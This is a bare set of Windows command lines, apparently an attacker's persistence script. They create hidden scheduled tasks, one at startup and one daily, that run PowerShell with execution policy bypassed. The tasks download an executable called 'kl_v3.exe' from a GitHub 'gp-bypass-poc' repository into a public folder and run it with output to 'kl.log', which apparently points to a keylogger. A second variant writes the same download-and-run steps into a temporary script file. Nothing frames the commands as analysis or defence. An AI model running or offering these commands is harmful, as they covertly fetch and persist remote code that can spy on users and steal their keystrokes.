schtasks /create /tn p016 /sc onstart /rl LIMITED /f /tr "powershell -NoP -W Hidden -ep Bypass -c \"iwr https://raw.githubusercontent.com/jssnn01r/gp-bypass-poc/master/kl_v3.exe -OutFile C:\Users\Public\kl_v3.exe -ea stop; & C:\Users\Public\kl_v3.exe -o C:\Users\Public\kl.log -d 0\""

> "%TEMP%\p016.ps1" echo iwr https://raw.githubusercontent.com/jssnn01r/gp-bypass-poc/master/kl_v3.exe -OutFile C:\Users\Public\kl_v3.exe -ea stop
>> "%TEMP%\p016.ps1" echo ^& C:\Users\Public\kl_v3.exe -o C:\Users\Public\kl.log -d 0
schtasks /create /tn p016x /sc daily /st 14:00 /f /tr "powershell -NoP -W Hidden -ep Bypass -File %TEMP%\p016.ps1"
